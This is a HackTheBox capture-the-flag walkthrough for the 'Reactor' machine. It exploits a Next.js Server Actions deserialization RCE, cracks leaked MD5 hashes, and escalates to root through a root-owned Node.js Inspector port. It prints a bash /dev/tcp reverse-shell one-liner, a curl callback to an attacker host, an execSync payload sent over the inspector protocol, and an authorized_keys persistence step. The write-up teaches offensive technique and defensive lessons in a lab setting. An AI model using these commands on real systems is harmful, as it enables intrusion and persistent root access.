# HackTheBox — Reactor Walkthrough

## Machine Info
- IP: 10.129.70.83
- OS: Linux (Ubuntu 24.04.4 LTS "Noble Numbat", kernel 6.8.0-117-generic)
- Hostname: `reactor`

## Summary
`ReactorWatch` is a Next.js 15.0.3 "nuclear reactor monitoring dashboard" exposed on port 3000, with SSH on 22. The foothold is an unauthenticated blind RCE (publicly tracked as CVE-2025-55182, "React2Shell") in the React Server Components / Flight protocol deserialization used by Next.js Server Actions — a crafted `multipart/form-data` POST with a `next-action` header and a constructor-walking gadget chain lets an attacker reach `Function`'s constructor and run arbitrary JS server-side. This lands a shell as the low-privileged `node` service account. From there, a SQLite database backing the app (`reactor.db`) leaks MD5 password hashes for two application users; the `engineer` hash cracks instantly against rockyou and turns out to also be a valid **system** account password, giving lateral movement and `user.txt`. Root is reached not through the `engineer` account's `lxd` group membership (a dead end on this box, since LXD isn't actually installed and the on-demand installer needs internet access this box doesn't have) but through a separate root-owned Node.js process — an "uptime monitor" — running with `--inspect=127.0.0.1:9229`. The Node Inspector (Chrome DevTools) protocol has no authentication of its own; anyone who can open a WebSocket to it can execute arbitrary JavaScript in that process, and since the process runs as root, that's game over.

## Reconnaissance
Full TCP port sweep (`nmap -p- --min-rate 2000 -T4`) found only two open ports:

| Port | Service |
|------|---------|
| 22/tcp | OpenSSH 9.6p1 (Ubuntu) |
| 3000/tcp | HTTP — Next.js app (nmap misidentified it as `ppp`) |

A targeted `-sC -sV` scan confirmed port 3000 is Next.js via response headers (`X-Powered-By: Next.js`, `x-nextjs-cache`, `x-nextjs-prerender`). With such a small surface, the web app on 3000 was clearly the intended entry point.

## Enumeration
- The homepage (`/`) renders "ReactorWatch | Core Monitoring System" — a fake reactor telemetry dashboard (core temp, control rods, on-site personnel, system logs). No login page, no visible auth boundary.
- `robots.txt` / `sitemap.xml` both fall through to the app's custom 404 — nothing there.
- The Next.js build ID (`L3bimJe_3LvBcFWAnK5L4`) was extracted from the RSC payload embedded in the HTML. The legacy pages-router `_buildManifest.js` only listed `/_app`/`/_error` since the app uses the App Router, so no route list was available that way.
- Directory fuzzing with `ffuf` (dirb `common.txt`) against the root found nothing beyond Next.js's own static asset paths — no exposed `/api` routes.
- Fingerprinting the exact Next.js version required digging into the downloaded JS chunks: the literal string `"15.0.3"` turned up in `/_next/static/chunks/517-d083b552e04dead1.js`.

## Exploitation (Foothold)
Next.js 15.0.3 sits at the boundary of a publicly disclosed RCE (CVE-2025-55182 / "React2Shell") in the RSC Flight-protocol deserialization path used by Server Actions. Before touching the target, the public PoC (`github.com/pkrasulia/CVE-2025-55182-NextJS-RCE-PoC`) was fetched and read in full:

- It POSTs `multipart/form-data` to `/` with a `next-action` header, which tells Next.js to parse the body as a Server Action / Flight payload.
- The body encodes a gadget chain — `"_formData":{"get":"$4:constructor:constructor"}` — that walks from an array's `constructor` up to `Function`'s constructor, then uses it to inject and execute arbitrary JS via `child_process.execSync()`, smuggling output out via a thrown `Error`.

Because the app runs in production mode, the HTTP response body only ever contains an opaque error digest (`{"digest":"..."}`) — no stack trace or output leakage — so a `500` response alone isn't proof of exploitation (any malformed Flight payload would 500). Confirmation was done out-of-band: a `nc` listener was started locally, the injected command was `curl http://<LHOST>:8000/rce-confirmed-<timestamp>`, and the callback was observed hitting the listener from the target IP — unambiguous proof of real command execution.

A stable reverse shell was obtained the same way, injecting `bash -c 'bash -i >& /dev/tcp/<LHOST>/4444 0>&1'` and catching it on a FIFO-backed `nc` listener (needed since the initial one-way listener had no way to send commands back). This landed as `node` (uid 999) in `/opt/reactor-app`, the app's own source directory.

## Privilege Escalation

### Stage 1: node → engineer (user.txt)
`/opt/reactor-app/reactor.db` (SQLite, world-readable by `node`) contains a `users` table with MD5 password hashes for the app's `admin` and `engineer` accounts:

```
1|admin|a203b22191d744a4e70ada5c101b17b8|administrator|admin@reactor.htb
2|engineer|39d97110eafe2a9a68639812cd271e8e|operator|engineer@reactor.htb
```

`john --format=raw-md5 --wordlist=rockyou.txt` cracked the `engineer` hash in under a second → password `reactor1`. That password also works for the real system account `engineer` (`su engineer` from the reverse shell, then confirmed over SSH). `/home/engineer/user.txt` was readable as `engineer` — **user.txt captured**.

### Stage 2: engineer → root (root.txt)
`id` as `engineer` showed group membership including `lxd`:
```
groups=1000(engineer),4(adm),24(cdrom),30(dip),46(plugdev),101(lxd)
```
`lxd` group membership is normally a straight path to root (create a privileged LXD container, bind-mount the host `/`, chroot in). On Ubuntu 24.04, though, `lxc`/`lxd` are just the `lxd-installer` wrapper package — LXD isn't actually installed, and running it triggers an on-demand `snap install lxd` against the Snap Store. That connection reset immediately (no working internet egress from this box), so this path was a dead end.

The real vector: `ss -tlnp` showed `127.0.0.1:9229` listening — the default Node.js Inspector (Chrome DevTools Protocol) port. `ps aux` identified the owning process as **root**:
```
root  1394  /usr/bin/node --inspect=127.0.0.1:9229 /opt/uptime-monitor/worker.js
```
run under the `reactor-app.service` systemd unit. The Node Inspector protocol has no authentication beyond a `Host` header DNS-rebind check — any process that can open a WebSocket to it can run arbitrary JavaScript in that Node instance via `Runtime.evaluate`, and since this instance runs as root, that's arbitrary code execution as root.

Neither the `ws` npm package nor Python's `websockets` module were installed on the box, so a small dependency-free WebSocket client was written in Node (manual HTTP Upgrade handshake + WebSocket frame masking/parsing) to speak the protocol directly:

```js
sendFrame({ id: 2, method: 'Runtime.evaluate', params: {
  expression: "process.mainModule.require('child_process').execSync('id').toString()",
  returnByValue: true
}});
```

Response: `"uid=0(root) gid=0(root) groups=0(root)\n"` — confirmed root code execution. The same channel was used to `cat /root/root.txt` directly, and to append an SSH public key to `/root/.ssh/authorized_keys` for a stable, verifiable root shell.

## Flags
- user.txt: obtained as `engineer` after cracking a leaked application password hash and reusing it as the system account password.
- root.txt: obtained via arbitrary JS execution against a root-owned Node.js process's debug Inspector port, reached locally as `engineer`.

## Lessons & Techniques
- **Framework version strings found in bundled JS aren't gospel** — this box's Next.js reported exactly the version a public RCE claims is patched at, yet the target was still exploitable. Trust empirical (ideally out-of-band) confirmation over a single fingerprint. Real-world analogue: CWE-502 (Deserialization of Untrusted Data) — React Server Components' Flight wire format is a deserialization protocol, and this bug class (gadget chains reaching `Function`'s constructor) is structurally the same as classic Java/PHP/.NET deserialization RCEs.
- **Password reuse across app and OS accounts** (CWE-521/CWE-798-adjacent) turned a leaked application-layer credential store into system lateral movement — always check app databases for creds even when hunting an OS-level foothold.
- **Group membership isn't privilege until the tooling backing it actually works.** `lxd` group membership is a famous privesc vector, but Ubuntu 24.04's snap-based LXD install requires internet access; always verify the underlying mechanism is actually functional before committing to a vector, and have a fallback enumeration pass (`ss -tlnp`, `ps aux`, systemd units) ready.
- **Debug/inspector interfaces bound to localhost are still a privilege boundary problem** if any lower-privileged local user can reach them (CWE-306-adjacent / real-world analogue: numerous Node.js Inspector RCE incidents, e.g. CVE-2018-7160-style debug-port abuse). `--inspect` should never be enabled on a long-running production/root process, even bound to loopback, on a multi-user host.
